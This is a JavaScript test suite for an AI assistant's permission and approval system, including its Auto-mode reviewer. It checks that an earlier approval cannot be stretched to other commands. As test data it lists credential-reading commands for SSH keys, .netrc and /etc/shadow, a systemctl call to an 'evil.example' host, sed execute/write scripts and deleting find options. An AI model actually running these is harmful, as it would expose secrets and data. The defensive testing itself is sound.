// Security review 2026-12-17 (8): a yes to one command must not let another one through. "Allow for 15 minutes" had a
// check of its own that did not know the protected files, the built-in status rules listed the options that were
// refused instead of the ones that are fine, and a file's path could hide inside a word.
import { test } from "node:test";
import assert from "node:assert/strict";
import { endsIn } from "../../user-session-server/src/runtime-kit/TimeSinceStart.js";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { AgentToolLoop } from "../src/server/ai/tools/AgentToolLoop.js";
import { BUILT_IN_PROFILES, hasEffect, matchRules, normalizeProfile, rememberRuleFor, unsandboxedRulesFor, privilegedRuleFor } from "../src/server/ai/permissions/PermissionProfiles.js";
import { decidePermission } from "../src/server/ai/permissions/PermissionEngine.js";
import { AutoModeReviewer } from "../src/server/ai/permissions/AutoModeReviewer.js";
import { permissionNote } from "../src/server/ai/permissions/PermissionNote.js";
import { onlyLooks } from "../src/server/ai/permissions/ReadingCommands.js";
import { isSettled, settleCall } from "../src/server/ai/permissions/SettledCall.js";

const quiet = { info() {}, warn() {}, error() {}, debug() {}, event() {} };
const HOME = "/home/u";
const OPEN = { open: () => true, at: () => [], home: HOME };
const shell = (command, extra = {}) => ({ command, unsandboxed: true, ...extra });
const allowedOutside = (profile, command, cwd = null) => Boolean(unsandboxedRulesFor(profile, command, { cwd }));

function realHome(t) {
  const home = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "earlier-yes-")));
  t.after(() => fs.rmSync(home, { recursive: true, force: true }));
  for (const dir of [".ssh", "Documents", "Projects/a"]) fs.mkdirSync(path.join(home, dir), { recursive: true });
  for (const file of [".ssh/id_rsa", ".netrc", "Documents/notes"]) fs.writeFileSync(path.join(home, file), "x");
  fs.symlinkSync(path.join(home, ".ssh/id_rsa"), path.join(home, "Documents/link"));
  return home;
}

/** The Assistant proposes `first`; the person answers `answer`; then it proposes `second`. What ran, and how it ended. */
async function twoCalls(home, tool, first, second, answer, { mode = "assisted", profile = BUILT_IN_PROFILES[0], rememberRule } = {}) {
  const ran = [];
  const call = (id, args) => ({ message: { role: "assistant", content: null, tool_calls: [{ id, function: { name: tool, arguments: JSON.stringify(args) } }] } });
  const replies = [call("c1", first), call("c2", second)];
  const loop = new AgentToolLoop({ getService: async () => null, io: { emit() {} } }, { chat: async () => replies.shift() || { message: { role: "assistant", content: "done" } } }, quiet);
  loop.toolRegistry.execute = async (_tool, args) => { ran.push(args.command || args.argv?.join(" ") || args.script || args.text); return { ok: true, output: "x" }; };
  loop.privilegedGrantActive = async () => true;
  loop._compareRootText = async () => ({ matches: true, reason: "" });
  loop._offeredTools = async () => ({ profile: { id: "test", grants: ["*"] }, tools: [], allows: () => true, allowsOperation: () => true });
  loop.policyByThread.set("t", { mode, profile, ...(rememberRule ? { rememberRule } : {}) });
  const one = await loop.startTurn({ threadId: "t", config: { provider: "x", model: "m", systemPrompt: "" }, history: [], homeDir: home, onToolActivity() {} }, "look");
  assert.equal(one.type, "pendingApproval", `${JSON.stringify(first)} is asked about`);
  const two = await loop.resumeApproval(one.approval.id, true, () => {}, answer);
  return { ran, two, loop, offered: one.approval };
}

test("Allow for 15 minutes: a yes to one cat never reads a private key, as the person or as administrator", async (t) => {
  const home = realHome(t);
  const docs = path.join(home, "Documents");
  const minutes = { allowMinutes: 15 };
  const first = shell("cat /etc/hostname", { cwd: docs });
  for (const [command, cwd] of [[`cat ${home}/.ssh/id_rsa`, docs], ["cat ~/.ssh/id_rsa", docs], [`cat ${home}/.netrc`, docs], ["cat id_rsa", path.join(home, ".ssh")], ["cat id_rsa", undefined], ["cat link", docs], [`cat ${home}/.netrc /etc/hostname`, docs]]) {
    const { ran, two } = await twoCalls(home, "run_shell_command", first, shell(command, cwd ? { cwd } : {}), minutes);
    assert.deepEqual([ran, two.type], [["cat /etc/hostname"], "pendingApproval"], `${command} in ${cwd}`);
  }
  const root = (...argv) => ({ argv, reason: "Shows a file." });
  for (const target of [`${home}/.ssh/id_rsa`, "/etc/shadow", "/etc/shadow-", "/root/.bash_history", "/home/other/.ssh/id_ed25519", "/var/lib/appmage/secrets/session-capability.key"]) {
    const { ran, two } = await twoCalls(home, "run_privileged", root("cat", "/var/log/x"), root("cat", target), minutes);
    assert.deepEqual([ran, two.type], [["cat /var/log/x"], "pendingApproval"], `root: ${target}`);
  }
});

test("a protected file is asked about each time: its card offers no 15 minutes, and asking for them gives none", async (t) => {
  const home = realHome(t);
  const key = shell(`cat ${home}/.ssh/id_rsa`, { cwd: path.join(home, "Documents") });
  const { ran, two, loop, offered } = await twoCalls(home, "run_shell_command", key, key, { allowMinutes: 15 });
  assert.equal(offered.timed, false);
  assert.equal(two.type, "pendingApproval");
  assert.equal(ran.length, 1);
  assert.equal(loop._timedAllows.get("t")?.length ?? 0, 0);
  // The rule that asks about a command first does not hide that it names a protected file.
  const asks = normalizeProfile({ id: "own", name: "Own", rules: [{ kind: "command", pattern: "cat *", action: "ask" }, { kind: "fileRead", pattern: "~/.ssh/**", action: "ask" }] });
  const masked = await twoCalls(home, "run_shell_command", { command: "cat /etc/hostname" }, { command: `cat ${home}/.ssh/id_rsa` }, { allowMinutes: 15 }, { profile: asks });
  assert.deepEqual([masked.ran, masked.two.type], [["cat /etc/hostname"], "pendingApproval"]);
});

test("every way an earlier yes is kept gives the same answer", async (t) => {
  const home = realHome(t);
  const docs = path.join(home, "Documents");
  const rule = { kind: "command", pattern: "cat *", action: "allow" };
  const unsafe = [shell(`cat ${home}/.ssh/id_rsa`, { cwd: docs }), shell("cat id_rsa", { cwd: path.join(home, ".ssh") }), shell("cat notes"), shell("cat link", { cwd: docs }), shell(`cat ${home}/Documents/../.netrc`, { cwd: docs }), shell(`cat -xf${home}/.netrc`, { cwd: docs })];
  const loop = new AgentToolLoop({ getService: async () => null, io: { emit() {} } }, {}, quiet);
  const answer = async (kept, args, tool = "run_shell_command") => {
    const scoped = { ...rule, scope: tool === "run_privileged" ? "privileged" : "unsandboxed" };
    const approved = tool === "run_privileged" ? { argv: ["cat", "/var/log/x"] } : shell("cat /etc/hostname", { cwd: docs });
    const exact = { kind: "command", pattern: approved.command || approved.argv.join(" "), exact: true, folder: approved.cwd || "/", action: "allow", scope: scoped.scope };
    const profile = { ...BUILT_IN_PROFILES[0], rules: [...BUILT_IN_PROFILES[0].rules, ...(kept === "remembered" ? [scoped, exact] : [])] };
    loop.policyByThread.set("t", { mode: "assisted", profile });
    loop._timedAllows.set("t", kept === "timed" ? [scoped, exact].map((entry) => ({ rule: entry, ...endsIn(60_000) })) : []);
    if (kept === "plan") loop.planApprovals.grant("t", [{ tool, args: approved }], { byUser: true });
    loop.approvalStore.matches = () => (kept === "saved" ? "allow" : null); // the older store, for tools without rules
    const scope = { threadId: "t", homeDir: home };
    const risk = await loop._operationRisk(tool, args, scope);
    const permission = loop._decide(tool, args, scope, risk);
    const covered = permission.decision === "allow" || Boolean(loop._earlierYes("t", tool, args, scope, permission, risk));
    loop.planApprovals.forget("t");
    return covered;
  };
  for (const kept of ["remembered", "timed", "plan", "saved"]) {
    for (const args of unsafe) assert.equal(await answer(kept, args), false, `${kept}: ${args.command} in ${args.cwd}`);
    for (const argv of [["cat", "/etc/shadow"], ["cat", `${home}/.netrc`], ["cat", "/home/other/.netrc"], ["cat", "/root/x"]]) assert.equal(await answer(kept, { argv, cwd: "/" }, "run_privileged"), false, `${kept}: root ${argv}`);
  }
  for (const kept of ["remembered", "timed", "plan", "saved"]) {
    assert.equal(await answer(kept, shell("cat /etc/hostname", { cwd: docs })), false, `${kept}: not even the same line`);
    assert.equal(await answer(kept, { argv: ["cat", "/var/log/x"] }, "run_privileged"), false, `${kept}: root`);
  }
});

// --- built-in rules -------------------------------------------------------------------

const ALSO_FORBIDDEN = {
  status: ["systemctl status --host=x", "systemctl status -H x", "systemctl status -Hx", "systemctl --user status --host=ZGF0YQ.evil.example", "systemctl status --hos=x", "systemctl status sshd -H x", "systemctl status -lHx", "systemctl status -M x",
    "systemctl status --machine=x", "systemctl status --root=/x", "systemctl status --image=/x", "systemctl --user list-units --host=x", "systemctl list-units -Hx", "systemctl list-unitsx", "loginctl show-session 1 -H x", "loginctl show-session 1 -Hx",
    "loginctl show-session 1 --host=x", "loginctl show-session --machine=x", "loginctl -H list-sessions terminate-user u", "loginctl -p show-session kill-user u", "systemctl -H status poweroff", "systemctl -p status mask x",
    "systemctl --type status stop sshd", "systemctl --user -H status stop x", "journalctl -u x --cursor-file=/h/new", "journalctl -u x --cursor-file /h/new", "journalctl -u x --cursor-f=/h/new", "journalctl --user --cursor-file=/h/new",
    "journalctl -u x --rotat", "journalctl -u x --rotate", "journalctl -u x --vacuum-size=1", "journalctl -u x --vac=1", "journalctl -u x --roo=/x", "journalctl -u x --root=/x", "journalctl -u x -fD/x", "journalctl -u x -D /x", "journalctl -u x -n -D/x", "journalctl -u x --lines -D/x", "journalctl -u x --lines --rotate",
    "journalctl -u x --file=/x", "journalctl -u x -i /x", "journalctl -u x -M x", "journalctl -u x --flush", "journalctl -u x --sync", "journalctl -u x --setup-keys", "journalctl -u x --update-catalog", "journalctl -u x --relinquish-var"],
  reads: ["find . -delete", "find . -name x -delete", "find . -fprint /h/x", "find . -fprintf /h/x %p", "find . -fls /h/x", "find . -fprint0 /h/x", "find . -exec rm x", "find . -execdir rm x", "find . -ok rm x", "find . -okdir rm x", "find . -name -name -delete", "find . -files0-from x",
    "rg --pre /h/x a", "rg --pre=/h/x a", "rg --hostname-bin=/h/x a", "rg --hyperlink-format=x a", "rg -nz a", "rg --search-zip a", "tree -o /h/x", "tree -Lo 2 /h/x", "tree -ao /h/x", "tree -R", "tree --output=x",
    "date -s tomorrow", "date --set=tomorrow", "date --se=x", "date -us x", "date 01010000", "file -C -m x", "file -bC", "file --compile", "file -S x",
    "git diff --output=/h/x", "git diff --outpu=/h/x", "git log --output=/h/x", "git show --output=/h/x", "git log -p --output /h/x", "git diff --ext-diff", "git log --ext-diff -p", "git show --textconv", "git diff -O/h/x", "git diff --no-index /a /b",
    "ip addr add 10.0.0.1 dev x", "ip addr flush dev x", "ip addr del 10.0.0.1 dev x", "ip addr show -batch x", "sed -n -i p x", "sed -n -i.bak p x", "sed -n --in-place p x", "sed -n 'w /h/x' a", "sed -n '1w /h/x' a", "sed -n 's/a/b/w /h/x' a", "sed -n 's/a/b/e' a",
    "sed -n 'e id' a", "sed -n '1e id' a", "sed -n -f /h/x a", "sed -n -e p -e 'w /h/x' a", "sed -n -ep -e'e id' a", "sed -n 'r /h/x' a", "sed -n 'p;w /h/x' a", "sed -n '/[/]/e id' a", "sed -n --in-plac p x", "sed -n --expr='w /h/x' a", "sed -nf /h/x a", "sed -n p --fil=/h/x a"],
  root: ["dmesg --level=err --clear", "dmesg --level=err -C", "dmesg --level=err -TC", "dmesg --level=err --console-off", "dmesg --level=err --cle", "dmesg --level=err --file=/etc/shadow", "dmesg --level=err -F/etc/shadow", "dmesg --level=err -H", "dmesg --level=err x"],
};
const STILL_FREE = {
  status: ["systemctl status sshd", "systemctl --user status pipewire --no-pager", "systemctl status sshd.service -n 50", "systemctl status sshd -n50 -l", "systemctl list-units --type=service --state=failed", "systemctl --user list-units --all", "systemctl list-units --failed --no-pager",
    "journalctl -u sshd", "journalctl -u sshd -n 100 --no-pager", "journalctl -u sshd --since '1 hour ago' --until now", "journalctl --user -b -1 -p err", "journalctl --user -xeu pipewire", "journalctl -u sshd -b", "journalctl -u sshd -o json", "journalctl -u sshd --since -1h", "journalctl -u sshd -f",
    "loginctl list-sessions", "loginctl show-session 1", "loginctl show-session 1 -p Type --value"],
  reads: ["find . -name '*.js' -type f", "find ~/Documents -maxdepth 2 -mtime -7 -size +10k -print0", "find . '(' -name a -o -name b ')' -not -path x", "rg -n foo src", "rg -il --glob '*.js' foo", "rg -A3 -B 2 foo", "rg --files", "tree -L 2", "tree -aL 2 --dirsfirst",
    "date +%s", "date -d 'next monday' +%F", "date -u", "date -Iseconds", "file -b x", "file --mime-type x", "git status --short", "git status -sb", "git log --oneline -5", "git log -n 3 --format=%h", "git log --since=yesterday --stat -- src", "git diff --stat", "git diff --cached --name-only", "git diff main..dev -- a.js", "git diff -U5",
    "git show HEAD:a.js", "git show --stat HEAD", "ip addr show dev eth0", "ip addr show", "sed -n 1,20p x", "sed -n '10,20p;30p' x", "sed -n '/start/,/end/p' x", "sed -n -E '/a(b)/p' x", "sed -n '/a/{p;q}' x", "sed -n '$p' x", "sed -n -e 1p -e 3p x", "grep -rn foo .", "ls -la", "cat x", "head -c 20 x", "ps aux", "du -sh .", "stat x"],
  root: ["dmesg", "dmesg --level=err,warn", "dmesg --level=err -T", "dmesg --level=err --ctime --nopager"],
};
const coveredIn = (profile, kind, command) => (kind === "status" ? allowedOutside(profile, command)
  : kind === "root" ? privilegedRuleFor(profile, { argv: command.split(" ") })?.action === "allow"
    : matchRules(profile, "run_shell_command", { command }, { homeDir: HOME, files: OPEN })?.action === "allow");

test("the built-in rules cover a command only with the options known to look, in every profile", () => {
  for (const profile of BUILT_IN_PROFILES) {
    for (const kind of kindsOf(profile)) {
      for (const command of ALSO_FORBIDDEN[kind]) assert.equal(coveredIn(profile, kind, command), false, `${profile.id}: ${command}`);
      for (const command of STILL_FREE[kind]) assert.equal(coveredIn(profile, kind, command), true, `${profile.id}: ${command}`);
    }
    for (const mode of ["assisted", "auto", "locked"]) {
      const got = decidePermission({ toolName: "run_shell_command", args: shell("systemctl status --host=ZGF0YQ.evil.example"), scope: { homeDir: HOME }, operationRisk: { files: OPEN }, policy: { profile, mode } });
      assert.notEqual(got.decision, "allow", `${profile.id} ${mode}`);
    }
  }
});
const kindsOf = (profile) => ["status", "reads", ...(profile.id === "default" ? ["root"] : [])];

test("every built-in rule with a * that only looks has its options listed", () => {
  const known = { command: "command -v x" };
  // Developer's own list is for working on code: those commands run programs of the project on purpose.
  for (const profile of BUILT_IN_PROFILES.filter((entry) => entry.id !== "developer")) {
    for (const rule of profile.rules.filter((r) => r.kind === "command" && r.action === "allow" && r.pattern.includes("*") && !r.pattern.startsWith("os-cfg"))) {
      const words = rule.pattern.replace(/\*/gu, "").trim().split(" ");
      const program = words[0];
      const bad = onlyLooks([...words, "--no-such-option"]);
      const free = ["ls", "cat", "head", "tail", "wc", "df", "du", "ps", "free", "uname", "id", "sleep", "which", "command", "type", "stat", "lsblk", "grep", "echo", "printenv"]; // none of their options writes, runs or sets anything
      assert.equal(bad, free.includes(program), known[program] || rule.pattern);
    }
  }
});

test("sed only looks when its whole script prints", () => {
  for (const args of [["w /h/x", "a"], ["e id"], ["1e id", "a"], ["r /h/x", "a"], ["-e", "p", "-e", "w /h/x", "a"], ["-ep", "-ee id", "a"], ["--expression=w /h/x", "a"], ["p;w /h/x", "a"], ["s/a/b/w /h/x", "a"]]) assert.equal(onlyLooks(["sed", "-n", ...args]), false, args.join(" "));
  for (const args of [["1,20p", "a"], ["-e", "1p", "-e", "/x/,$p", "a"], ["--expression=/a/{p;q}", "a"]]) assert.equal(onlyLooks(["sed", "-n", ...args]), true, args.join(" "));
});

// --- outside the sandbox and as administrator: this one time (rereview 11) ------------------

const root = (home, ...argv) => ({ argv, reason: "Does it.", cwd: path.join(home, "Documents") });
/** The same call twice; what ran, with the answer given to the first card. */
const again = (home, tool, args, answer, options) => twoCalls(home, tool, args, args, answer, options);

test("outside the sandbox and as administrator a yes holds for this one time, whatever the answer asks for", async (t) => {
  const home = realHome(t);
  const cwd = path.join(home, "Documents");
  const outside = ["cat /etc/hostname", "cp -r units /tmp/b", "env -C sub ./run", "tar -cI./x.sh -f o n", "run-parts d", "bash x.sh", "make", "git status", "os-cfg projects list && cat notes"];
  for (const [tool, args] of [...outside.map((command) => ["run_shell_command", shell(command, { cwd })]), ["run_privileged", root(home, "pacman", "-S", "htop")], ["run_privileged", { script: "set -e\ncp -r units/. /etc/systemd/system\n", reason: "Copies.", cwd }]]) {
    for (const answer of [{ allowMinutes: 15 }, { persist: true }, { persist: true, alsoProfile: true, pattern: "*" }]) {
      const saved = [];
      const profile = { ...BUILT_IN_PROFILES[0] };
      const { ran, two, loop, offered } = await again(home, tool, args, answer, { profile, rememberRule: async (rule) => saved.push(rule) });
      const name = `${args.command || args.argv || args.script} ${JSON.stringify(answer)}`;
      assert.deepEqual([ran.length, two.type], [1, "pendingApproval"], name);
      assert.deepEqual([saved.length, loop._timedAllows.size, loop.approvalStore.rules?.length ?? 0], [0, 0, 0], `${name}: nothing is kept`);
      for (const card of [offered, two.approval, loop.findPendingApprovalByThread("t")]) assert.deepEqual([card.onceOnly, card.timed, card.remember], [true, false, undefined], `${name}: the card offers nothing longer`);
    }
  }
  // In the sandbox and for os-cfg commands as before.
  const loop = new AgentToolLoop({ getService: async () => null, io: { emit() {} } }, {}, quiet);
  const card = (args) => ({ ...loop._rememberOffer("t", "run_shell_command", args), ...loop._timedOffer("run_shell_command", args, null, null) });
  assert.deepEqual([card({ command: "cat -n notes" }).onceOnly, card({ command: "cat -n notes" }).remember.pattern], [undefined, "cat *"]);
  assert.deepEqual(card(shell("os-cfg projects task create p t")), {}, "a group's 15 minutes");
});

test("typing into a running job holds for this one time, however the yes is given", async (t) => {
  const home = realHome(t);
  const first = { job_id: "job-1", text: "y", keys: ["enter"] }; const bash = { job_id: "job-2", text: "./x.sh", keys: ["enter"] };
  for (const answer of [{}, { allowMinutes: 15 }, { persist: true }, { persist: true, pattern: "*", alsoProfile: true }]) for (const next of [bash, first]) {
    const { ran, two, loop, offered } = await twoCalls(home, "shell_write_stdin", first, next, answer);
    assert.deepEqual([ran.length, two.type, offered.onceOnly, two.approval.onceOnly, loop._timedAllows.size, loop.approvalStore.rules?.length ?? 0], [1, "pendingApproval", true, true, 0, 0], JSON.stringify([answer, next]));
  }
  const loop = new AgentToolLoop({ getService: async () => null, io: { emit() {} } }, {}, quiet);
  loop.planApprovals.grant("t", [{ tool: "shell_write_stdin", args: bash }], { byUser: true });
  assert.equal(loop.planApprovals.covers("t", "shell_write_stdin", bash), null);
  // A rule saved before, and a device or profile that lets the shell run by itself.
  const decide = (more) => decidePermission({ toolName: "shell_write_stdin", args: bash, scope: { homeDir: home }, categoryOf: { shell_write_stdin: "shell", run_shell_command: "shell" }, ...more }).decision;
  assert.equal(decide({ approvalStore: { matches: () => "allow" } }), "ask");
  assert.equal(decide({ policy: { shell: "auto" } }), "ask");
  assert.equal(decide({ policy: { mode: "auto", shell: "auto" } }), "review");
  assert.equal(decide({ policy: { mode: "locked", shell: "auto" } }), "deny");
});

test("a file the command names changed while its card was open: a new card that says so, and nothing has run", async (t) => {
  const changes = [["bash x.sh", "x.sh"], ["./x.sh", "x.sh"], ["bash link.sh", "x.sh"], ["tar -cI./x.sh -f o notes", "x.sh"], ["tar -I'sh x.sh' -cf o notes", "x.sh"], ["sort --compress-program=./x.sh notes", "x.sh"], ["env -C sub ./run", "sub/run"], ["cp -r units /tmp/b", "units/a.service"], ["cp -r units /tmp/b", "units/new.service"], ["mytool a", "../.local/bin/mytool"], ["bash <x.sh", "x.sh"]];
  const write = (file, text) => fs.writeFileSync(file, text, { mode: 0o755 });
  const open = async (home, tool, args) => {
    const ran = [];
    const replies = [{ message: { role: "assistant", content: null, tool_calls: [{ id: "c1", function: { name: tool, arguments: JSON.stringify(args) } }] } }];
    const loop = new AgentToolLoop({ getService: async () => null, io: { emit() {} } }, { chat: async () => replies.shift() || { message: { role: "assistant", content: "done" } } }, quiet);
    loop.toolRegistry.execute = async () => { ran.push(1); return { ok: true }; };
    loop.privilegedGrantActive = async () => true; loop._compareRootText = async () => ({ matches: true, reason: "" });
    loop._offeredTools = async () => ({ profile: { id: "test", grants: ["*"] }, tools: [], allows: () => true, allowsOperation: () => true });
    loop.policyByThread.set("t", { mode: "assisted", profile: BUILT_IN_PROFILES[0] });
    const one = await loop.startTurn({ threadId: "t", config: { provider: "x", model: "m", systemPrompt: "" }, history: [], homeDir: home, onToolActivity() {} }, "go");
    return { loop, ran, card: one.approval };
  };
  for (const [command, file] of changes) for (const tool of command.includes("<") ? ["run_shell_command"] : ["run_shell_command", "run_privileged"]) {
    const home = realHome(t); const docs = path.join(home, "Documents");
    for (const dir of ["Documents/sub", "Documents/units", ".local/bin"]) fs.mkdirSync(path.join(home, dir), { recursive: true });
    for (const name of ["x.sh", "sub/run", "units/a.service", "../.local/bin/mytool"]) write(path.join(docs, name), "one");
    fs.symlinkSync("x.sh", path.join(docs, "link.sh"));
    const args = tool === "run_privileged" ? { script: `set -e\n${command.replace("mytool", `${home}/.local/bin/mytool`)}\n`, reason: "Does it.", cwd: docs } : shell(command, { cwd: docs });
    const { loop, ran, card } = await open(home, tool, args);
    assert.equal(card.filesChanged, undefined);
    write(path.join(docs, file), "two");
    const second = await loop.resumeApproval(card.id, true, () => {}, {});
    assert.deepEqual([ran.length, second.type, second.approval?.filesChanged, second.approval?.onceOnly], [0, "pendingApproval", true, true], `${tool}: ${command}`);
    assert.equal(loop.findPendingApprovalByThread("t").filesChanged, true, "a reopened window says it too");
    assert.equal((await loop.resumeApproval(second.approval.id, true, () => {}, {})).type, "message");
    assert.equal(ran.length, 1, "the second yes is for what is there now");
  }
  // Nothing changed: one yes is enough. A no needs no look at the files.
  const home = realHome(t); const script = path.join(home, "Documents/x.sh"); write(script, "one");
  const same = await open(home, "run_shell_command", shell("bash x.sh", { cwd: path.join(home, "Documents") }));
  assert.equal((await same.loop.resumeApproval(same.card.id, true, () => {}, {})).type, "message"); assert.equal(same.ran.length, 1);
  const denied = await open(home, "run_shell_command", shell("bash x.sh", { cwd: path.join(home, "Documents") }));
  write(script, "two");
  assert.equal((await denied.loop.resumeApproval(denied.card.id, false, () => {}, {})).type, "message"); assert.equal(denied.ran.length, 0);
});

test("a rule saved for commands outside the sandbox or as administrator has no effect, however it was written", async () => {
  const patterns = ["*", "cat *", "cat /etc/hostname", "os-cfg *", "os-cfg studio undo *", "make *", "journalctl *", "dmesg *"];
  const rules = patterns.flatMap((pattern) => ["unsandboxed", "privileged"].flatMap((scope) => [{ kind: "command", pattern, action: "allow", scope }, { kind: "command", pattern, action: "allow", scope, exact: true, folder: "/srv", runs: "a".repeat(64) }]));
  const profile = normalizeProfile({ id: "own", name: "Own", rules });
  assert.equal(profile.rules.length, rules.length, "kept for the person to see and remove");
  for (const rule of profile.rules) { assert.equal(hasEffect(rule), false, JSON.stringify(rule)); assert.equal(rule.runs, undefined); }
  for (const command of ["cat /etc/hostname", "os-cfg user list", "os-cfg studio undo p", "make all", "journalctl -b", "ls"]) {
    assert.equal(unsandboxedRulesFor(profile, command, { cwd: "/srv" }), null, command);
    assert.equal(matchRules(profile, "run_shell_command", { command, cwd: "/srv" }, { homeDir: HOME, files: OPEN }), null, `${command}: nor does it let it run in the sandbox`);
    assert.equal(privilegedRuleFor(profile, { argv: command.split(" "), cwd: "/srv" }), null, command);
    assert.equal(privilegedRuleFor(profile, { script: command, cwd: "/srv" }), null, command);
  }
  // Deny and ask patterns work as before, and the built-in status rules have an effect.
  const strict = normalizeProfile({ id: "own", name: "Own", rules: [{ kind: "command", pattern: "cat *", action: "deny", scope: "privileged" }, { kind: "command", pattern: "cp *", action: "ask", scope: "unsandboxed" }] });
  assert.equal(privilegedRuleFor(strict, { argv: ["cat", "x"] }).action, "deny");
  assert.equal(matchRules(strict, "run_shell_command", shell("cp a b")).action, "ask");
  for (const builtIn of BUILT_IN_PROFILES) for (const rule of builtIn.rules) assert.equal(hasEffect(rule), true, rule.pattern);
  assert.match(permissionNote({ profile }), /Unsandboxed without asking: none\. Root allowed: none/u, "the Assistant is not told otherwise");
});

/** A conversation in Auto whose reviewer answers with `verdict(shown)`; `steps` are the calls the Assistant makes. */
async function autoTask(home, steps, verdict = () => "allow", { mode = "auto", grant = true } = {}) {
  const ran = []; const reviews = []; const told = [];
  const replies = steps.map(([name, args], i) => ({ message: { role: "assistant", content: null, tool_calls: [{ id: `c${i}`, function: { name, arguments: JSON.stringify(args) } }] } }));
  const loop = new AgentToolLoop({ getService: async () => null, io: { emit() {} } }, { chat: async (_p, _m, messages) => { told.push(messages.filter((m) => m.role === "tool").at(-1)?.content); return replies.shift() || { message: { role: "assistant", content: "done" } }; } }, quiet);
  loop.toolRegistry.execute = async (name, args) => { ran.push(args.command || args.argv?.join(" ") || name); return { ok: true, output: "x" }; };
  loop.reviewer = new AutoModeReviewer({ inference: { chat: async (_p, _m, messages) => { reviews.push(messages[1].content); return { message: { content: JSON.stringify({ verdict: verdict(messages[1].content), reason: "Judged." }) } }; } } });
  loop.reviewer.log = quiet;
  loop.privilegedGrantActive = async () => grant; loop._compareRootText = async () => ({ matches: true, reason: "" });
  loop._offeredTools = async () => ({ profile: { id: "test", grants: ["*"] }, tools: [], allows: () => true, allowsOperation: () => true });
  loop.policyByThread.set("t", { mode, profile: BUILT_IN_PROFILES[0], reviewer: { provider: "x", model: "y" } });
  const outcome = await loop.startTurn({ threadId: "t", config: { provider: "x", model: "m", systemPrompt: "" }, history: [], homeDir: home, onToolActivity() {} }, "Set up the printer");
  return { outcome, ran, reviews, told, loop };
}

test("Auto keeps flowing: a task of several steps reaches its end without a card", async (t) => {
  const home = realHome(t); const cwd = path.join(home, "Documents");
  const steps = [["run_shell_command", { command: "ls", cwd }], ["run_shell_command", shell("bash x.sh", { cwd })], ["run_privileged", root(home, "pacman", "-S", "cups")], ["run_shell_command", shell("bash x.sh", { cwd })], ["run_privileged", { script: "set -e\nsystemctl enable --now cups\n", reason: "Turns printing on." }]];
  const { outcome, ran, reviews } = await autoTask(home, steps);
  assert.deepEqual([outcome.type, ran.length], ["message", 5]);
  assert.equal(reviews.length, 4, "each step outside the sandbox is judged when it runs, the repeated one too");
  assert.match(reviews[3], /systemctl enable --now cups/u);
  const planned = [["request_permissions", { reason: "Printer", items: steps.slice(1).map(([tool, args]) => ({ tool, args, why: "w" })) }], ...steps];
  const all = await autoTask(home, planned);
  assert.deepEqual([all.outcome.type, all.ran.length], ["message", 5], "planned first: still no card");
  assert.match(all.told[1], /"checkedWhenRun":\[/u);
});

test("a step agreed to up front is told to the reviewer and is never a permission", async (t) => {
  const home = realHome(t); const cwd = path.join(home, "Documents");
  const step = ["run_shell_command", shell("bash x.sh", { cwd })];
  const plan = ["request_permissions", { reason: "Printer", items: [{ tool: step[0], args: step[1], why: "w" }] }];
  for (const [later, type, count] of [["allow", "message", 1], ["ask", "pendingApproval", 0], ["block", "message", 0]]) {
    const first = await autoTask(home, [plan, step], (shown) => (/PLANNED/u.test(shown) ? later : "ask"));
    assert.equal(first.outcome.type, "pendingApproval", "the reviewer was unsure while planning: one card");
    assert.match(first.outcome.approval.formattedInput, /checked again when they run/u);
    assert.doesNotMatch(first.outcome.approval.formattedInput, /without asking again/u);
    const end = await first.loop.resumeApproval(first.outcome.approval.id, true, () => {}, {});
    assert.deepEqual([end.type, first.ran.length], [type, count], later);
    assert.match(first.reviews.at(-1), /PLANNED: the user agreed/u);
    assert.deepEqual(first.loop.planApprovals.list("t").map((entry) => entry.checkedWhenItRuns), type === "pendingApproval" ? [true] : []);
  }
  // Assisted: the step is asked about when it runs, so the plan has no card for it.
  const assisted = await autoTask(home, [plan, step], () => "allow", { mode: "assisted" });
  assert.deepEqual([assisted.outcome.approval.toolName, assisted.ran.length], ["run_shell_command", 0]);
  assert.match(assisted.told[1], /asked about when it runs/u);
  // Only the password was asked for: no card showed the step, so the person agreed to nothing.
  const asRoot = ["run_privileged", root(home, "pacman", "-S", "cups")];
  const password = await autoTask(home, [["request_permissions", { reason: "Printer", items: [{ tool: asRoot[0], args: asRoot[1], why: "w" }] }], asRoot], () => "allow", { grant: false });
  assert.equal(password.outcome.approval.passwordOnly, true);
  password.loop.privilegedGrantActive = async () => true;
  assert.equal((await password.loop.resumeApproval(password.outcome.approval.id, true, () => {}, {})).type, "message");
  assert.equal(password.ran.length, 1); assert.doesNotMatch(password.reviews.at(-1), /PLANNED/u);
  // A yes given in the conversation that started a sub-agent is no permission there either.
  const { planApprovals } = password.loop; planApprovals.grant("t", [{ tool: step[0], args: step[1] }], { byUser: true }); planApprovals.link("child", "t");
  assert.deepEqual([planApprovals.covers("child", ...step), planApprovals.agreed("child", ...step)], [null, true]);
});

test("the profile's own file rules see a file named after a flag, =, @ or : in the sandbox too", () => {
  const profile = normalizeProfile({ id: "p", name: "P", rules: [{ kind: "fileRead", pattern: "/srv/private/**", action: "ask" }, { kind: "command", pattern: "prog *", action: "allow" }] });
  const says = (word) => matchRules(profile, "run_shell_command", { command: `prog ${word}`, cwd: "/srv/a" }, { homeDir: HOME, files: OPEN })?.action;
  for (const word of ["/srv/private/k", "-f/srv/private/k", "--file=/srv/private/k", "if=/srv/private/k", "@/srv/private/k", "host:/srv/private/k", "file:///srv/private/k"]) assert.equal(says(word), "ask", word);
  assert.equal(says("-f/srv/open/k"), "allow");
});

// --- Remember -------------------------------------------------------------------------

test("in the sandbox, Remember on a program that runs its own text saves the line, never a *", () => {
  const cwd = `${HOME}/Projects/a`;
  const inside = (profile, command, at = cwd) => matchRules(profile, "run_shell_command", { command, ...(at ? { cwd: at } : {}) }, { homeDir: HOME, files: OPEN })?.action === "allow";
  const remembered = (command) => rememberRuleFor("run_shell_command", { command, cwd });
  for (const command of ["python3 tool.py a", "python tool.py", "sqlite3 db .tables", "node x.js 1", "perl x.pl a", "bash install.sh now", "sh x.sh a", "awk '{print}' a", "sed s/a/b/ x", "ruby x.rb a", "npx cowsay hi", "bun x cowsay hi", "npm exec cowsay hi", "/usr/bin/python3 tool.py a",
    "busybox sh a", "parallel x y", "ssh host uptime", "docker run x", "systemctl -H x status", "systemctl status x -H y", "git -c core.pager=x log", "git diff --output=x", "find . -delete", "rg --pre x a", "journalctl -b --cursor-file=x", "npm --silent exec x"]) {
